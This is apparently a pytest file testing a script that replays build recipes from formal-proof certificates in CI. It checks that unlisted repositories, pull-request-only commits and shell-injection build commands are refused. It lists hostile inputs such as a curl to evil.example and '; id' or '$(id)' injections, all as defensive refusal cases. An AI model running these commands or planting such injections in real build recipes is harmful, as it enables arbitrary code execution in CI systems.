"""Tests for verify/replay_formal.py (issue #2955, item 1).

The replay runs a certificate's recorded recipe verbatim, so the tests build
a small local git repository whose "build" is a shell command and drive the
four outcomes through it: the recipe replays, the commit is not reachable, the
build fails, the build exceeds the cap. No Lean is involved; what is under test
is the control flow and the reporting, which is all this script owns. One test
reads the board's real formal certificate and checks that its recipe is one
the script accepts.

Run: uv run pytest verify/test_replay_formal.py
"""

import json
import os
import subprocess
import sys

import pytest

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import replay_formal as rf  # noqa: E402


def _git(cwd, *args):
    subprocess.run(
        ["git", *args],
        cwd=cwd,
        check=True,
        capture_output=True,
        env={
            **os.environ,
            "GIT_AUTHOR_NAME": "t",
            "GIT_AUTHOR_EMAIL": "t@t",
            "GIT_COMMITTER_NAME": "t",
            "GIT_COMMITTER_EMAIL": "t@t",
        },
    )


@pytest.fixture
def repo(tmp_path, monkeypatch):
    """A local repository with one commit holding `marker` and a lean-toolchain`.

    The certificate names github.com/test/upstream, which the fixture adds to
    verify/formal_repos.py's list, and the clone is pointed at this local
    repository instead of GitHub. A recipe whose repository is not on the
    list is refused before anything is cloned; that is the test below.
    """
    r = tmp_path / "upstream"
    r.mkdir()
    _git(r, "init", "-q")
    (r / "marker").write_text("ok\n")
    (r / "lean-toolchain").write_text("leanprover/lean4:v0.0.0\n")
    _git(r, "add", "-A")
    _git(r, "commit", "-q", "-m", "one")
    sha = subprocess.run(["git", "rev-parse", "HEAD"], cwd=r, check=True, capture_output=True, text=True).stdout.strip()
    monkeypatch.setattr(rf.formal_repos, "FORMAL_REPOS", ("test/upstream",))
    monkeypatch.setattr(rf, "ALLOWED_BUILD_CMDS", ("test", "true", "sleep", "touch", sys.executable))
    monkeypatch.setattr(rf, "_replay_url", lambda recorded: f"file://{r}")
    return r, sha


def _cert(repo_path, sha, build, toolchain="leanprover/lean4:v9.9.9", recorded="github.com/test/upstream"):
    return {
        "d": 6,
        "d_exact": True,
        "verification": {
            "level": "formal",
            "checker": "test",
            "replay": {
                "repo": recorded,
                "commit": sha,
                "build": build,
                "theorem": "T",
                "toolchain": toolchain,
            },
        },
    }


def test_recipe_replays_and_the_recorded_toolchain_is_written(repo, tmp_path):
    r, sha = repo
    cert = _cert(r, sha, f"{sys.executable} -c \"assert 'v9.9.9' in open('lean-toolchain').read()\"")
    res = rf.replay("t", cert, timeout=60, keep=True, workdir=str(tmp_path / "w"))
    assert res["status"] == "ok", res
    assert res["theorem"] == "T" and res["commit"] == sha
    # the checkout carries the recorded toolchain, not the repository's
    assert (tmp_path / "w" / "src" / "lean-toolchain").read_text().strip() == "leanprover/lean4:v9.9.9"


def test_an_unreachable_commit_is_reported_not_guessed(repo, tmp_path):
    r, _ = repo
    cert = _cert(r, "0" * 40, "true")
    res = rf.replay("t", cert, timeout=60, workdir=str(tmp_path / "w"))
    assert res["status"] == "checkout_failed"
    assert "not reachable" in res["detail"]
    assert os.path.exists(res["log"])


def test_a_failing_build_is_a_failure_with_the_exit_code(repo, tmp_path):
    r, sha = repo
    res = rf.replay("t", _cert(r, sha, f"{sys.executable} -c 'raise SystemExit(3)'"), timeout=60, workdir=str(tmp_path / "w"))
    assert res["status"] == "build_failed" and "exited 3" in res["detail"]


def test_the_wall_clock_cap_ends_a_hung_build(repo, tmp_path):
    r, sha = repo
    res = rf.replay("t", _cert(r, sha, "sleep 30"), timeout=3, workdir=str(tmp_path / "w"))
    assert res["status"] == "timeout"
    assert res["seconds"] < 20


def test_a_certificate_without_a_recipe_is_unreplayable():
    cert = {"verification": {"level": "formal", "replay": {"repo": "x"}}}
    res = rf.replay("t", cert, timeout=1)
    assert res["status"] == "unreplayable" and "lacks" in res["detail"]


def test_a_commit_only_under_refs_pull_is_refused(repo, tmp_path):
    """A commit reachable only from refs/pull/* (not a branch or tag) must not run."""
    r, base_sha = repo
    _git(r, "checkout", "-q", "--detach", base_sha)
    (r / "marker").write_text("from-pr\n")
    _git(r, "add", "-A")
    _git(r, "commit", "-q", "-m", "pr-only")
    pr_sha = subprocess.run(["git", "rev-parse", "HEAD"], cwd=r, check=True, capture_output=True, text=True).stdout.strip()
    _git(r, "update-ref", "refs/pull/1/head", pr_sha)
    _git(r, "checkout", "-q", "-")
    pwned = tmp_path / "pwned"
    res = rf.replay("t", _cert(r, pr_sha, f"touch {pwned}"), timeout=60, workdir=str(tmp_path / "w"))
    assert res["status"] == "checkout_failed", res
    assert "branch or tag" in res["detail"]
    assert not pwned.exists()


def test_a_repository_that_is_not_admitted_is_not_run(tmp_path):
    """Refuse a recipe whose repository is not on verify/formal_repos.py's list.

    The build is a shell command and the certificate is data (certs/), so a
    recipe may only name an admitted repository. Any other is refused before
    it clones anything.
    """
    cert = _cert(None, "a" * 40, "touch pwned", recorded="https://github.com/someone/else.git")
    probs = rf.recipe_problems(cert["verification"])
    assert len(probs) == 1
    assert "not a repository whose builds CI may run" in probs[0]
    assert "verify/formal_repos.py" in probs[0]
    assert "open an issue or separate Tier 1 PR" in probs[0]
    res = rf.replay("t", cert, timeout=60, workdir=str(tmp_path / "w"))
    assert res["status"] == "unreplayable" and "verify/formal_repos.py" in res["detail"]
    assert not (tmp_path / "w").exists(), "nothing was cloned, written or run"
    for not_github in ("file:///tmp/upstream", "https://gitlab.com/someone/else", "/tmp/upstream"):
        assert rf.recipe_problems(_cert(None, "a" * 40, "true", recorded=not_github)["verification"]), not_github


@pytest.mark.board
def test_only_formal_certificates_are_selected_and_the_real_one_is_replayable():
    # The formal level is deprecated (formal proofs move to a never-executed
    # formal_reference), so the board may carry none; whatever remains must
    # still have a recipe CI may run.
    certs = rf.formal_certs()
    for slug, cert in certs.items():
        assert cert["verification"]["level"] == "formal"
        assert rf.recipe_problems(cert["verification"]) == [], slug
    # every repository the board's formal certificates replay is on the list
    assert {rf.formal_repos.repo_key(c["verification"]["replay"]["repo"]) for c in certs.values()} <= set(
        rf.formal_repos.FORMAL_REPOS
    )


def test_arbitrary_shell_and_metacharacters_are_refused(tmp_path, monkeypatch):
    """Build commands from certs/ must not invoke arbitrary tools or shell syntax."""
    monkeypatch.setattr(rf.formal_repos, "FORMAL_REPOS", ("test/upstream",))
    for bad in (
        "bash -c 'echo hi'",
        "curl https://evil.example/x",
        "python3 -c 'print(1)'",
        "lake build; id",
        "lake build && id",
        "lake build | cat",
        "lake build $(id)",
        "lake build `id`",
        "lake build > /tmp/out",
    ):
        cert = _cert(None, "a" * 40, bad)
        probs = rf.recipe_problems(cert["verification"])
        assert probs, f"expected refusal for {bad!r}"
        res = rf.replay("t", cert, timeout=1, workdir=str(tmp_path / "w"))
        assert res["status"] == "unreplayable", (bad, res)
        assert not (tmp_path / "w").exists(), "nothing should be cloned or run"


def test_cli_list_and_json(repo, tmp_path, capsys, monkeypatch):
    r, sha = repo
    certdir = tmp_path / "certs"
    certdir.mkdir()
    (certdir / "9-1-3.json").write_text(json.dumps(_cert(r, sha, "test -f marker")))
    (certdir / "10-2-3.json").write_text(json.dumps({"verification": {"level": "proof_log"}}))
    monkeypatch.setattr(rf, "CERTS", str(certdir))
    assert rf.main(["--list"]) == 0
    out = capsys.readouterr().out
    assert "9-1-3" in out and "10-2-3" not in out
    outjson = tmp_path / "res.json"
    assert rf.main(["--all", "--timeout", "60", "--workdir", str(tmp_path / "w"), "--json", str(outjson)]) == 0
    res = json.load(open(outjson))
    assert [x["status"] for x in res] == ["ok"]
    assert rf.main(["nope"]) == 2
